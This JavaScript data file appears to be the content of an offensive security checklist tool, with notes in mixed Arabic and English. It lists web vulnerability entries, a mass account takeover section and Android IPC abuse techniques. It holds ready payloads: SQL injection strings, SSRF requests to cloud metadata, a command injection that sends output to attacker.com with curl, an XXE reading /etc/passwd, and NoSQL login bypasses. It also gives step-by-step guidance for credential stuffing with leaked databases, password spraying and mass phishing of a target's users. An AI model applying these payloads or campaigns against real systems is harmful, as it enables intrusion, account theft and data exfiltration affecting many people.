{id:'fin34',name:'IDOR via Predictable File Paths',sev:'critical',tags:['idor','file-path'],desc:'ملفات accessible بـ predictable paths',detail:`<ul><li><code>/uploads/2024/01/user_123_invoice.pdf</code></li><li>غير user_123 لـ user ID تاني</li></ul>`},
{id:'fin35',name:'Blind SQL Injection via Sorting Parameter',sev:'high',tags:['sqli','blind','sorting'],desc:'Blind SQLi في sorting/ordering parameters',detail:`<ul><li><code>?sort=name</code> → جرب <code>?sort=(SELECT SLEEP(5))</code></li><li>Time-based blind SQLi</li></ul>`},
{id:'fin36',name:'GraphQL — Information Disclosure via Deprecated Fields',sev:'high',tags:['graphql','info-disclosure','deprecated'],desc:'Deprecated fields بتكشف sensitive data',detail:`<ul><li>Introspection → دور على deprecated: true fields</li><li>بعضها بيرجع: passwords, tokens, internal IDs</li></ul>`},
{id:'fin37',name:'SSRF via HTML Import Feature',sev:'critical',tags:['ssrf','html','import'],desc:'SSRF في HTML import/embed feature',detail:`<ul><li><code>POST /embed {"url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin39',name:'CSRF on OAuth Revoke Token Endpoint',sev:'high',tags:['csrf','oauth','token'],desc:'CSRF على OAuth revoke token',detail:`<ul><li><code>POST /oauth/revoke</code> بدون CSRF protection</li><li>ممكن تـ revoke access token للـ victim</li></ul>`},
{id:'fin40',name:'Prototype Pollution via URL Query String',sev:'critical',tags:['prototype-pollution','url'],desc:'Prototype pollution عبر URL parameters',detail:`<ul><li><code>?__proto__[isAdmin]=true</code></li><li><code>?__proto__.toString=alert</code></li></ul>`},
{id:'fin41',name:'SSRF via Notification Endpoint Discovery',sev:'high',tags:['ssrf','notification'],desc:'SSRF عبر notification delivery endpoint',detail:`<ul><li>أي feature بتبعت notifications لـ URL</li><li>جرب internal IPs</li></ul>`},
{id:'fin42',name:'XSS via HTTP Request in Service Worker',sev:'high',tags:['xss','service-worker'],desc:'XSS عبر service worker injection',detail:`<ul><li>لو ممكن تسجل malicious service worker</li><li>بتتحكم في كل الـ requests</li></ul>`},
{id:'fin43',name:'Insecure Deserialization in Session Token',sev:'critical',tags:['deserialization','session','rce'],desc:'Session token هو serialized object',detail:`<ul><li>PHP: <code>O:4:"User":1:{s:4:"role";s:5:"admin";}</code></li><li>استخدم phpggc للـ gadget chains</li></ul>`},
{id:'fin44',name:'CORS — Vary Origin Header Not Set',sev:'high',tags:['cors','cache'],desc:'Vary: Origin مش موجود = cache poisoning possible',detail:`<ul><li>لو CORS response مش فيها Vary: Origin</li><li>الـ cache ممكن يخزن response بـ wrong Access-Control-Allow-Origin</li></ul>`},
{id:'fin45',name:'Race Condition — Simultaneous Login Sessions Creation',sev:'high',tags:['race-condition','session'],desc:'إنشاء sessions متعددة في نفس الوقت',detail:`<ul><li>ابعت 10 login requests في parallel</li><li>بعض الـ apps بتسمح بـ 1 session بس = ممكن تتجاوز</li></ul>`},
{id:'fin46',name:'SSRF via Health Check Endpoint',sev:'critical',tags:['ssrf','health-check'],desc:'SSRF في health check feature',detail:`<ul><li><code>POST /admin/health-check {"endpoint":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin47',name:'Clickjacking on Social Login Button',sev:'high',tags:['clickjacking','oauth'],desc:'Clickjacking على social login = forced OAuth',detail:`<ul><li>iframe على الـ login page</li><li>victim بيضغط social login = يـ authorize attacker</li></ul>`},
{id:'fin48',name:'Second-Order SSRF via Stored URL',sev:'critical',tags:['ssrf','stored','second-order'],desc:'SSRF بيتنفذ لاحقاً من stored URL',detail:`<ul><li>خزن internal URL في الـ profile</li><li>لما الـ app يستخدم الـ URL لاحقاً = SSRF</li></ul>`},
{id:'fin49',name:'Mass Assignment via PATCH Endpoint',sev:'critical',tags:['mass-assignment','patch'],desc:'Mass assignment عبر PATCH',detail:`<ul><li><code>PATCH /users/me {"name":"x","role":"admin","verified":true}</code></li></ul>`},
{id:'fin50',name:'GraphQL — Cursor-based Pagination IDOR',sev:'high',tags:['graphql','idor','pagination'],desc:'IDOR عبر pagination cursors',detail:`<ul><li>Cursor = encoded resource ID</li><li>Decode cursor → غير ID → encode تاني</li></ul>`},
{id:'fin51',name:'Blind SSRF via DNS Rebinding in Browser',sev:'critical',tags:['ssrf','dns-rebinding','browser'],desc:'DNS rebinding attack via browser',detail:`<ul><li>DNS record: أول resolve = server IP</li><li>ثاني resolve = 127.0.0.1</li><li>الـ browser بيعمل request للـ localhost</li></ul>`},
{id:'fin52',name:'IDOR in Password Change via Old Token',sev:'critical',tags:['idor','password-change','token'],desc:'تغيير باسورد user تاني بـ token قديم',detail:`<ul><li>احتفظ بـ reset token</li><li>استخدمه لتغيير باسورد user تاني</li></ul>`},
{id:'fin53',name:'XSS via CSS Import in User-Controlled Style',sev:'medium',tags:['xss','css','import'],desc:'XSS عبر CSS @import',detail:`<ul><li><code>@import url('https://evil.com/evil.css')</code></li><li>لو الـ user يقدر يحدد CSS</li></ul>`},
{id:'fin54',name:'Race Condition on Admin Approval',sev:'critical',tags:['race-condition','admin','approval'],desc:'Race condition على admin approval process',detail:`<ul><li>ابعت action قبل ما الـ admin يـ approve وبعد ما يـ submit request</li></ul>`},
{id:'fin55',name:'SSRF via Excel Formula External Reference',sev:'high',tags:['ssrf','excel','formula'],desc:'SSRF عبر Excel external references',detail:`<ul><li><code>=[http://169.254.169.254/]Sheet1!A1</code></li><li>لو الـ server بيعمل process للـ Excel</li></ul>`},
{id:'fin56',name:'Type Juggling in Session Token Validation',sev:'critical',tags:['type-juggling','session','php'],desc:'Type juggling في session validation',detail:`<ul><li>PHP: <code>if ($token == $expected)</code></li><li>ابعت: <code>token=0</code> → <code>0 == 'abc123'</code> = true</li></ul>`},
{id:'fin57',name:'IDOR via GraphQL Cursor Decode',sev:'high',tags:['idor','graphql','cursor'],desc:'IDOR عبر decoding GraphQL cursors',detail:`<ul><li><code>cursor = base64('User:123')</code></li><li>غير 123 لـ ID تاني وـ encode تاني</li></ul>`},
{id:'fin58',name:'Blind XSS via Error Report in Admin',sev:'critical',tags:['xss','blind','admin'],desc:'Blind XSS في admin error reports',detail:`<ul><li>أي error بيوصل للـ admin</li><li>حقن XSS payload في error messages</li></ul>`},
{id:'fin59',name:'SSRF via SMTP Header Injection',sev:'critical',tags:['ssrf','smtp','injection'],desc:'SSRF عبر SMTP server interaction',detail:`<ul><li>gopher://localhost:25/ لإرسال emails من internal server</li></ul>`},
{id:'fin60',name:'Stored XSS via File Preview Feature',sev:'high',tags:['xss','stored','file-preview'],desc:'Stored XSS في file preview',detail:`<ul><li>ارفع HTML file</li><li>الـ preview بيـ render الـ HTML = XSS</li></ul>`},
{id:'fin61',name:'Race Condition on Loyalty Points Redemption',sev:'critical',tags:['race-condition','financial','loyalty'],desc:'Race condition على استبدال loyalty points',detail:`<ul><li>ابعت redemption requests في parallel</li><li>ممكن تـ redeem أكتر من الـ balance</li></ul>`},
{id:'fin62',name:'SSRF via Third-party API Proxy',sev:'high',tags:['ssrf','proxy'],desc:'SSRF عبر API proxy feature',detail:`<ul><li><code>POST /proxy {"target":"http://internal-service/"}</code></li></ul>`},
{id:'fin63',name:'DOM XSS via Angular Template',sev:'high',tags:['dom','xss','angular'],desc:'DOM XSS في Angular applications',detail:`<ul><li><code>{{constructor.constructor('alert(1)')()}}</code></li><li>Angular template injection</li></ul>`},
{id:'fin64',name:'Insecure Password Reset — No User Verification',sev:'critical',tags:['password-reset','ato'],desc:'Reset password بدون التحقق من الـ user',detail:`<ul><li>هل الـ reset يطلب الـ current password؟</li><li>هل في any verification قبل التغيير؟</li></ul>`},
{id:'fin65',name:'IDOR in API Key Management',sev:'critical',tags:['idor','api-key'],desc:'الوصول لـ API keys بتاعة users تانيين',detail:`<ul><li><code>GET /api-keys/victim_id</code></li><li><code>DELETE /api-keys/victim_id</code></li></ul>`},
{id:'fin66',name:'HTTP Request Smuggling — Admin Access',sev:'critical',tags:['smuggling','admin','bypass'],desc:'Request smuggling للوصول للـ admin panel',detail:`<ul><li>Smuggle request لـ /admin</li><li>الـ internal request بيـ bypass الـ authentication</li></ul>`},
{id:'fin67',name:'Race Condition on Free Tier API Calls',sev:'high',tags:['race-condition','api','rate-limit'],desc:'Race condition على free tier limits',detail:`<ul><li>Free tier: 100 API calls/month</li><li>Race condition = unlimited calls</li></ul>`},
{id:'fin68',name:'SSRF via Sitemap Generator',sev:'high',tags:['ssrf','sitemap'],desc:'SSRF في sitemap generation feature',detail:`<ul><li><code>POST /generate-sitemap {"url":"http://internal-service/"}</code></li></ul>`},
{id:'fin69',name:'Blind Command Injection via Hostname Field',sev:'critical',tags:['cmdi','hostname','blind'],desc:'Blind command injection في hostname field',detail:`<ul><li><code>hostname=evil.com; curl attacker.com/$(id)</code></li><li>استخدم interactsh للـ OOB</li></ul>`},
{id:'fin70',name:'IDOR via Sequential Transaction IDs',sev:'critical',tags:['idor','transaction','financial'],desc:'Transaction IDs sequential = predictable',detail:`<ul><li><code>GET /transactions/1234</code> → جرب 1233, 1235</li><li>الـ transactions بتاعة users تانيين</li></ul>`},
{id:'fin71',name:'XSS via Template Literal in JS Code',sev:'high',tags:['xss','js','template-literal'],desc:'XSS عبر template literals',detail:`<ul><li><code>var msg = 'Hello &#36;{location.hash.slice(1)}'</code></li><li>URL: <code>#alert(1)</code></li></ul>`},
{id:'fin72',name:'CSRF via DNS Rebinding',sev:'high',tags:['csrf','dns-rebinding'],desc:'CSRF عبر DNS rebinding',detail:`<ul><li>DNS rebinding → browser بيعتبر evil.com هو 127.0.0.1</li><li>ممكن تعمل CSRF على localhost services</li></ul>`},
{id:'fin73',name:'Race Condition on Reward Points Expiry',sev:'high',tags:['race-condition','financial','points'],desc:'Race condition على expiry rewards points',detail:`<ul><li>Points بتنتهي في نهاية الشهر</li><li>ابعت spend request في آخر ثانية + بعد الانتهاء</li></ul>`},
{id:'fin74',name:'SSRF via Payment Gateway Callback',sev:'critical',tags:['ssrf','payment'],desc:'SSRF في payment gateway callback URL',detail:`<ul><li><code>POST /payment/configure {"callback_url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin75',name:'Stored XSS via Chat Application',sev:'critical',tags:['xss','stored','chat'],desc:'Stored XSS في chat messages',detail:`<ul><li>حقن XSS في chat message</li><li>كل user في الـ chat room بيتأثر</li></ul>`},
{id:'fin76',name:'IDOR in Multi-Tenant Settings',sev:'critical',tags:['idor','multi-tenancy','settings'],desc:'IDOR على tenant settings',detail:`<ul><li><code>PUT /tenants/competitor_id/settings</code></li></ul>`},
{id:'fin77',name:'Race Condition on Delete + Restore',sev:'high',tags:['race-condition','delete'],desc:'Race condition على delete + restore',detail:`<ul><li>ابعت delete + restore في parallel</li><li>الـ item ممكن يتحذف بدون ما يتـ restore</li></ul>`},
{id:'fin78',name:'SSRF via Slack Integration Setup',sev:'high',tags:['ssrf','slack'],desc:'SSRF في Slack integration configuration',detail:`<ul><li><code>POST /integrations/slack {"webhook_url":"http://internal/"}</code></li></ul>`},
{id:'fin79',name:'Blind XXE via Error Messages',sev:'high',tags:['xxe','blind','error'],desc:'Blind XXE عبر error-based exfiltration',detail:`<ul><li><code>&lt;!ENTITY % file SYSTEM "file:///etc/passwd"&gt;</code></li><li>استخدم OOB exfiltration</li></ul>`},
{id:'fin80',name:'IDOR in Subscription Management',sev:'critical',tags:['idor','subscription'],desc:'IDOR على subscription management',detail:`<ul><li><code>DELETE /subscriptions/victim_id</code></li><li>إلغاء subscription لـ user تاني</li></ul>`},
{id:'fin81',name:'HTTP Smuggling → Reflected XSS',sev:'critical',tags:['smuggling','xss'],desc:'Request smuggling → reflected XSS',detail:`<ul><li>Smuggle request بـ XSS payload في الـ prefix</li><li>الـ victim's request بيـ append للـ prefix</li></ul>`},
{id:'fin82',name:'Race Condition on Account Verification Code',sev:'high',tags:['race-condition','verification'],desc:'Race condition على verification code',detail:`<ul><li>ابعت verification requests في parallel</li><li>ممكن ينتج account verified بدون valid code</li></ul>`},
{id:'fin83',name:'SSRF via GPT/AI Integration',sev:'critical',tags:['ssrf','ai'],desc:'SSRF في AI integration features',detail:`<ul><li><code>POST /ai/analyze {"document_url":"http://internal/"}</code></li><li>بعض الـ AI features بتفتح URLs للـ analysis</li></ul>`},
{id:'fin84',name:'IDOR in Admin User Activity Monitor',sev:'critical',tags:['idor','admin','activity'],desc:'IDOR على admin activity monitoring',detail:`<ul><li><code>GET /admin/activity?user_id=victim_id</code></li></ul>`},
{id:'fin85',name:'Type Confusion — String to Boolean',sev:'critical',tags:['type-confusion','logic-flaw'],desc:'String بيتتعامل كـ boolean',detail:`<ul><li><code>{"is_admin":"true"}</code> vs <code>{"is_admin":true}</code></li><li>بعض الـ languages بتحسب أي non-empty string = true</li></ul>`},
{id:'fin86',name:'Second-Order SQL Injection via Username',sev:'critical',tags:['sqli','second-order'],desc:'Second-order SQLi عبر username',detail:`<ul><li>سجل بـ username: <code>admin'--</code></li><li>لما يتاستخدم في SQL query تاني = SQLi</li></ul>`},
{id:'fin87',name:'SSRF via Custom Branding Logo URL',sev:'high',tags:['ssrf','branding'],desc:'SSRF في custom branding configuration',detail:`<ul><li><code>POST /settings/branding {"logo_url":"http://internal/"}</code></li></ul>`},
{id:'fin88',name:'Race Condition on Multi-Factor Auth Setup',sev:'high',tags:['race-condition','2fa'],desc:'Race condition على 2FA setup',detail:`<ul><li>ابعت setup + delete 2FA في parallel</li></ul>`},
{id:'fin89',name:'IDOR via Message Threading',sev:'high',tags:['idor','messaging'],desc:'IDOR في message threading',detail:`<ul><li><code>GET /messages/thread/victim_id</code></li></ul>`},
{id:'fin90',name:'Blind XSS via User Feedback Form',sev:'critical',tags:['xss','blind','feedback'],desc:'Blind XSS في feedback forms',detail:`<ul><li>feedback بيتراجع من admin</li><li>حقن XSS payload = admin's session</li></ul>`},
{id:'fin91',name:'SSRF via Import from Cloud Storage',sev:'critical',tags:['ssrf','cloud-storage'],desc:'SSRF في import from cloud storage feature',detail:`<ul><li><code>POST /import {"source":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin92',name:'Race Condition on Concurrent API Key Generation',sev:'high',tags:['race-condition','api-key'],desc:'Race condition على API key generation',detail:`<ul><li>ابعت multiple key generation requests في parallel</li></ul>`},
{id:'fin93',name:'IDOR in Two-Factor Device Management',sev:'high',tags:['idor','2fa','device'],desc:'IDOR على 2FA devices',detail:`<ul><li><code>DELETE /users/victim_id/2fa/devices/1</code></li></ul>`},
{id:'fin94',name:'Stored XSS via Email Template Editor',sev:'critical',tags:['xss','stored','email'],desc:'Stored XSS في email template editor',detail:`<ul><li>حقن في email templates</li><li>كل user يستلم الـ email بيتنفذ عنده الـ XSS</li></ul>`},
{id:'fin95',name:'SSRF via Monitoring Tool Integration',sev:'high',tags:['ssrf','monitoring'],desc:'SSRF في monitoring integration',detail:`<ul><li><code>POST /monitoring {"endpoint":"http://internal/health"}</code></li></ul>`},
{id:'fin96',name:'Race Condition on Concurrent Withdrawals',sev:'critical',tags:['race-condition','financial','withdrawal'],desc:'Concurrent withdrawals أكبر من الـ balance',detail:`<ul><li>ابعت 10 withdrawal requests في parallel</li></ul>`},
{id:'fin97',name:'IDOR in Organization Member List',sev:'high',tags:['idor','organization'],desc:'IDOR على member list',detail:`<ul><li><code>GET /organizations/competitor_id/members</code></li></ul>`},
{id:'fin98',name:'XSS via CSS Injection in Theme Customization',sev:'high',tags:['xss','css','theme'],desc:'XSS عبر CSS injection في theme customization',detail:`<ul><li><code>body { background: url('javascript:alert(1)') }</code></li></ul>`},
{id:'fin99',name:'SSRF via Thumbnail Generation Service',sev:'critical',tags:['ssrf','thumbnail'],desc:'SSRF في thumbnail generation',detail:`<ul><li><code>POST /thumbnails {"source_url":"http://internal/"}</code></li></ul>`},
{id:'fin100',name:'Complete Account Takeover Chain — All Vectors',sev:'critical',tags:['ato','chain','complete'],desc:'ATO شامل يجمع كل الـ vectors',detail:`<ul><li>سلسلة كاملة: Recon → Subdomain Takeover → OAuth CSRF → 2FA Bypass → Full ATO</li><li>1. Enumerate subdomains</li><li>2. Find dangling CNAME → Takeover</li><li>3. Use subdomain as OAuth redirect_uri</li><li>4. Send OAuth URL to victim (CSRF)</li><li>5. Victim authorizes → Attacker gets code</li><li>6. Exchange code → Access token</li><li>7. Use token → Disable 2FA via IDOR</li><li>8. Password reset → Full ATO</li></ul>`}
]}
,{id:'mass_ato',title:'Mass Account Takeover Techniques',icon:'👥',color:'#7f1d1d',items:[
{id:'mato01',name:'Credential Stuffing — Leaked Database Attack',sev:'critical',tags:['ato','mass','credential-stuffing'],desc:'استخدام leaked credentials لـ takeover حسابات كتيرة',detail:`<ul><li>حمل leaked databases من: HaveIBeenPwned, DeHashed</li><li>استخدم tool زي Snipr أو Hydra</li><li>جرب credentials على الـ target</li><li>الـ people بيعيدوا استخدام passwords = success rate عالي</li></ul>`},
{id:'mato02',name:'Password Spray — No Lockout',sev:'critical',tags:['ato','mass','password-spray'],desc:'جرب password واحد شائع على كل الـ usernames',detail:`<ul><li>اجمع usernames من: LinkedIn, email enumeration, user directory</li><li>جرب: Password1, Summer2024!, Company@123</li><li>ابعت request واحد لكل user = مش بيـ trigger lockout</li><li>استخدم Burp Intruder مع low thread count</li></ul>`},
{id:'mato03',name:'Broken Authentication — Remember Me Token Prediction',sev:'critical',tags:['ato','mass','remember-me','prediction'],desc:'خمين remember_me tokens لـ multiple users',detail:`<ul><li>لو الـ token = HMAC(user_id + timestamp)</li><li>لو user_id معروف = احسب الـ token لأي user</li><li>جرب لـ admin (user_id=1) أول حاجة</li></ul>`},
{id:'mato04',name:'Session Token Prediction — Sequential',sev:'critical',tags:['ato','mass','session','prediction'],desc:'الـ session IDs sequential = takeover لأي account',detail:`<ul><li>سجل دخول مرات وحلل الـ session IDs</li><li>لو الفرق = 1 أو pattern واضح</li><li>خمن الـ session بتاع الـ victim بناءً على timing</li></ul>`},
{id:'mato05',name:'Forgot Password — No Rate Limit + Short Token',sev:'critical',tags:['ato','mass','password-reset','brute-force'],desc:'Brute force على short reset tokens لـ multiple accounts',detail:`<ul><li>Token 6 digits = 1M احتمال فقط</li><li>مفيش rate limit = جرب كل الاحتمالات</li><li>اعمل automation: لكل user → اطلب reset → brute force الـ token</li></ul>`},
{id:'mato06',name:'JWT Secret Weak — All Tokens Forgeable',sev:'critical',tags:['ato','mass','jwt','brute-force'],desc:'Crack الـ JWT secret = تزوير tokens لأي user',detail:`<ul><li>استخدم hashcat: <code>hashcat -m 16500 tokens.txt wordlist.txt</code></li><li>لو الـ secret = password أو company name = تقدر تولد tokens لأي user_id</li><li>غير user_id في الـ payload لـ أي user</li></ul>`},
{id:'mato07',name:'Mass Assignment in Registration — Admin for All',sev:'critical',tags:['ato','mass','mass-assignment','registration'],desc:'Mass assignment في register = كل المستخدمين الجدد admin',detail:`<ul><li><code>POST /register {"email":"x","password":"x","role":"admin"}</code></li><li>لو شغال = أنت وأي حد يعمل account بيبقى admin</li></ul>`},
{id:'mato08',name:'IDOR on User List — Enumerate Then Takeover',sev:'critical',tags:['ato','mass','idor','enumeration'],desc:'IDOR على user list = جمع كل الـ IDs ثم ATO',detail:`<ul><li><code>GET /api/users?page=1&limit=1000</code></li><li>استخرج كل الـ user IDs</li><li>اعمل ATO على كل ID عبر IDOR endpoints</li></ul>`},
{id:'mato09',name:'Password Reset — Host Header Poisoning at Scale',sev:'critical',tags:['ato','mass','password-reset','host-header'],desc:'Host header poisoning على كل المستخدمين',detail:`<ul><li>ابعت reset request لكل user بـ Host: attacker.com</li><li>كل token بيوصل لـ attacker</li><li>استخدم Burp Intruder مع email list</li></ul>`},
{id:'mato10',name:'OAuth — Pre-hijacking All New Registrations',sev:'critical',tags:['ato','mass','oauth','pre-hijack'],desc:'Pre-hijack accounts قبل ما users يسجلوا',detail:`<ul><li>جمع قائمة emails من LinkedIn/leaks</li><li>سجل بكل email قبل أصحابها</li><li>لما الـ victim يسجل بـ OAuth = merge = أنت عندك access</li></ul>`},
{id:'mato11',name:'Insecure Password Reset — user_id in Body',sev:'critical',tags:['ato','mass','idor','password-reset'],desc:'IDOR في reset endpoint = تغيير باسورد أي user',detail:`<ul><li><code>POST /reset-password {"user_id":1,"token":"x","password":"new"}</code></li><li>غير user_id من 1 لـ 1000 = takeover لكل الـ accounts</li></ul>`},
{id:'mato12',name:'SQL Injection — Dump All Password Hashes',sev:'critical',tags:['ato','mass','sqli','data-exfil'],desc:'SQLi → dump كل الـ password hashes → crack',detail:`<ul><li>SQLi في أي endpoint</li><li><code>' UNION SELECT id,email,password FROM users--</code></li><li>استخدم hashcat لـ crack الـ hashes</li><li>Login بالـ cracked passwords</li></ul>`},
{id:'mato13',name:'GraphQL — Mass User Data Extraction',sev:'critical',tags:['ato','mass','graphql','data-exfil'],desc:'GraphQL query لجلب كل الـ users',detail:`<ul><li><code>{users{id email password_hash session_token}}</code></li><li>لو الـ query مش محمية = dump كل الـ users</li><li>استخدم الـ session tokens مباشرة بدون crack</li></ul>`},
{id:'mato14',name:'Account Enumeration → Targeted Attacks',sev:'high',tags:['ato','mass','enumeration'],desc:'Enumerate كل الـ usernames ثم attack',detail:`<ul><li>استخدم forgot password لـ enumeration</li><li>استخدم registration لـ enumeration</li><li>اجمع قائمة emails → password spray → ATO</li></ul>`},
{id:'mato15',name:'API Key Exposure — All Users\' Keys Accessible',sev:'critical',tags:['ato','mass','api-key','idor'],desc:'IDOR على API keys = access لـ كل accounts',detail:`<ul><li><code>GET /api/keys → بترجع keys بتاعة users تانيين</code></li><li>استخدم الـ API keys للوصول للـ accounts</li></ul>`},
{id:'mato16',name:'Session Fixation at Scale',sev:'critical',tags:['ato','mass','session-fixation'],desc:'Session fixation على multiple users',detail:`<ul><li>لو الـ app بيقبل session ID في URL: <code>?session=KNOWN_ID</code></li><li>ابعت links للـ victims بـ session ID معروف</li><li>بعد login = الـ session بتاعتك = ATO</li></ul>`},
{id:'mato17',name:'Weak Default Passwords — Mass Login',sev:'critical',tags:['ato','mass','default-creds'],desc:'Default passwords على newly created accounts',detail:`<ul><li>بعض الـ apps بتولد default password (اسم الشركة, 123456, Welcome1)</li><li>اجمع emails من directory → جرب default passwords</li><li>يشتغل خصوصاً على corporate apps</li></ul>`},
{id:'mato18',name:'NoSQL Injection — Auth Bypass for All',sev:'critical',tags:['ato','mass','nosql','injection'],desc:'NoSQL injection = تسجيل دخول بدون password',detail:`<ul><li><code>POST /login {"email":{"$regex":".*"},"password":{"$ne":""}}</code></li><li>بيرجع أول user في الـ DB (غالباً admin)</li><li>لو شغال = access لـ most privileged account</li></ul>`},
{id:'mato19',name:'SAML — Signature Not Validated — Any User',sev:'critical',tags:['ato','mass','saml','signature'],desc:'SAML بدون signature validation = login كأي user',detail:`<ul><li>امسح الـ signature من الـ SAML response</li><li>غير الـ NameID لـ email أي user</li><li>ابعت الـ SAML response = logged in as anyone</li></ul>`},
{id:'mato20',name:'Export All Users via Admin API',sev:'critical',tags:['ato','mass','api','admin','data-exfil'],desc:'Admin API بدون auth = export كل الـ users',detail:`<ul><li><code>GET /api/admin/users/export</code></li><li><code>GET /api/admin/users?limit=99999</code></li><li>الـ response بيحتوي على: emails, hashes, tokens, PII</li></ul>`},
{id:'mato21',name:'Cache Poisoning → Steal Sessions at Scale',sev:'critical',tags:['ato','mass','cache','xss','session'],desc:'Cache poisoning بـ XSS = سرقة sessions من كل الـ visitors',detail:`<ul><li>Host header → XSS payload في cache</li><li>كل user يزور الـ page = XSS بيتنفذ = session theft</li><li>Automation: collect sessions = mass ATO</li></ul>`},
{id:'mato22',name:'Subdomain Takeover → Phishing at Scale',sev:'critical',tags:['ato','mass','subdomain','phishing'],desc:'Subdomain takeover لـ phishing campaign واسعة',detail:`<ul><li>خذ control على login.target.com</li><li>اعمل phishing page مطابقة</li><li>ابعت phishing emails لكل الـ employees/users</li><li>Collect credentials = mass ATO</li></ul>`},
{id:'mato23',name:'Insecure Direct Object Reference — User Iterator',sev:'critical',tags:['ato','mass','idor'],desc:'IDOR مع sequential IDs = iterate على كل الـ users',detail:`<ul><li><code>for i in range(1, 10000): GET /users/{i}</code></li><li>استخرج: emails, session tokens, API keys</li><li>استخدمهم لـ mass ATO</li></ul>`},
{id:'mato24',name:'Email Verification Not Required — Bulk Registration',sev:'high',tags:['ato','mass','email-verification'],desc:'تسجيل بدون email verification = bulk fake accounts',detail:`<ul><li>سجل آلاف accounts بدون valid emails</li><li>استخدمهم لـ: scraping, spam, abuse</li></ul>`},
{id:'mato25',name:'Race Condition on Token Generation — Same Token Multiple Users',sev:'critical',tags:['ato','mass','race-condition','token'],desc:'Race condition = نفس الـ reset token لأكتر من user',detail:`<ul><li>ابعت reset requests لـ multiple users في نفس الوقت</li><li>لو الـ token generator مش thread-safe = collision</li><li>نفس الـ token = أي منهم يقدر يـ takeover الـ accounts التانية</li></ul>`}
]}
];

const androidSections = [
  {
    id:"android",
    label:"&#x1F916;&nbsp; Android Only &mdash; بدون Burp",
    labelClass:"section-android",
    categories:[
      {icon:"&#x1F4CB;",name:"Exported Components",sec:"android",items:[
        {t:"Exported Activity Abuse",s:"critical",sc:"افتح drozer وشوف الـ activities اللي exported=true بدون permission. جرب: adb shell am start -n com.target/.AdminActivity وشوف لو بتفتح بدون login."},
        {t:"Exported Service Abuse",s:"high",sc:"ابعت intent لـ exported service بدون permission وشوف لو بيعمل operations حساسة زي token refresh أو data sync بدون auth check."},
        {t:"Exported Broadcast Receiver Abuse",s:"high",sc:"ابعت broadcast بنفس الـ action اللي الـ receiver بيسمعه. مثال: ابعت PAYMENT_SUCCESS broadcast بدون ما تدفع وشوف لو الـ app بتفعّل الـ feature."},
        {t:"Exported Content Provider Abuse",s:"critical",sc:"استخدم drozer: content --query content://com.target.app.provider/users وشوف لو بيرجع data بدون auth. جرب SQL injection في الـ where parameter."},
        {t:"Arbitrary Activity Launch",s:"high",sc:"ابعت intent لـ exported activity مع extras حساسة زي user_id أو auth_token وشوف لو بتعمل action بناءً عليها بدون validation."},
        {t:"Activity Hijacking",s:"high",sc:"عمل app بتسجل نفس الـ intent-filter زي الـ target. لما الـ user يضغط login link في browser، app بتاعتك بتفتح بدل الـ original وبتسرق الـ credentials."},
        {t:"Activity Spoofing",s:"high",sc:"عمل activity شكلها زي الـ login screen بتاع الـ target app وخليها تفتح لما يبدأ الـ user يكتب. social engineering بامتياز."},
        {t:"Service Hijacking",s:"high",sc:"الـ app بتستخدم implicit intent لتشغيل service. عمل app بتسجل نفس الـ intent-filter وبتاخد الـ data اللي كانت رايحة للـ original service."},
        {t:"Broadcast Theft",s:"high",sc:"سجل broadcast receiver بنفس الـ action زي com.target.PASSWORD_RESET_TOKEN. الـ broadcast اللي فيه الـ reset token هيوصلك أنت بدل الـ app."},
        {t:"Broadcast Injection",s:"high",sc:"ابعت broadcast بـ action خاص بالـ app زي SESSION_REFRESH أو PAYMENT_CONFIRMED وشوف لو الـ app بتعمل action حساس بناءً عليه."},
        {t:"Activity Task Injection",s:"high",sc:"استغل الـ task affinity عشان تحقن activity في task الـ target app. الـ user بيشوف UI بتاعك وهو فاكر إنه في الـ app الأصلية."},
      ]},
      {icon:"&#x1F517;",name:"Intent &amp; IPC",sec:"android",items:[
        {t:"Intent Redirection",s:"critical",sc:"الـ app بتاخد intent من الـ user وبتمرره لـ startActivity بدون check. ابعت nested intent يفتح exported activity أو يقرأ file خارج الـ sandbox."},
        {t:"Intent Spoofing",s:"high",sc:"عمل app تبعت intent بنفس الـ action اللي الـ target component بيستقبله. ابعت ACTION_VIEW بـ file:// URI يخلي الـ app تفتح ملف حساس."},
        {t:"Intent Injection",s:"high",sc:"لو الـ app بتبني intent من deep link parameter، حقن قيم غير متوقعة عشان تغير الـ component اللي هيتفتح أو الـ data اللي هتتبعت."},
        {t:"Intent Interception",s:"high",sc:"سجل receiver بأعلى priority لنفس implicit intent. الـ system هيبعت الـ intent لـ app بتاعتك الأول وتقدر تسرق الـ data أو تعدلها."},
        {t:"Intent Replay",s:"medium",sc:"التقط intent حساس زي auth callback وعيد إرساله. لو الـ app مش بتستخدم nonce، ممكن يسبب re-authentication أو duplicate actions."},
        {t:"Nested Intent Redirection",s:"critical",sc:"الـ app بتاخد intent وبتمرره لـ startActivity بدون تحقق. ابعت intent بـ extras فيها nested intent يشغل exported admin activity."},
        {t:"Parcelable Injection",s:"high",sc:"استغل lazy deserialization في Parcelable. ابعت malicious serialized object كـ extra في intent عشان تنفذ code أو تعمل type confusion."},
        {t:"Pending Intent Hijacking",s:"high",sc:"الـ app بتبعت PendingIntent بـ implicit intent لـ third-party. عمل app تسجل نفس الـ intent-filter وتستخدم الـ PendingIntent بامتيازات الـ app الأصلية."},
        {t:"Mutable Pending Intent Abuse",s:"high",sc:"الـ app بتبعت PendingIntent بدون FLAG_IMMUTABLE. قدر تعدل الـ action أو الـ component أو الـ data قبل ما يتنفذ."},
        {t:"Pending Intent Privilege Escalation",s:"critical",sc:"الـ app بتعمل PendingIntent بـ empty intent وبتبعته لـ third-party. الـ third-party يقدر يملأه بأي action وينفذه بامتيازات الـ target app."},
        {t:"Binder Abuse",s:"high",sc:"فحص الـ Binder interfaces المكشوفة بـ Frida وشوف لو في methods حساسة بتتقبل calls من أي process بدون permission check."},
        {t:"AIDL Abuse",s:"high",sc:"لو الـ AIDL interface مكشوف بدون permission، اعمل client يكلم الـ service مباشرة ويطلب sensitive operations زي read user data."},
        {t:"Cross-App Privilege Escalation via IPC",s:"critical",sc:"استخدم app بـ lower privileges عشان تكلم IPC component بـ higher privileges. الـ component مش بيتحقق من هوية المتصل وبينفذ العملية بامتياز عالي."},
      ]},
      {icon:"&#x1F4C1;",name:"Content Providers &amp; File System",sec:"android",items:[
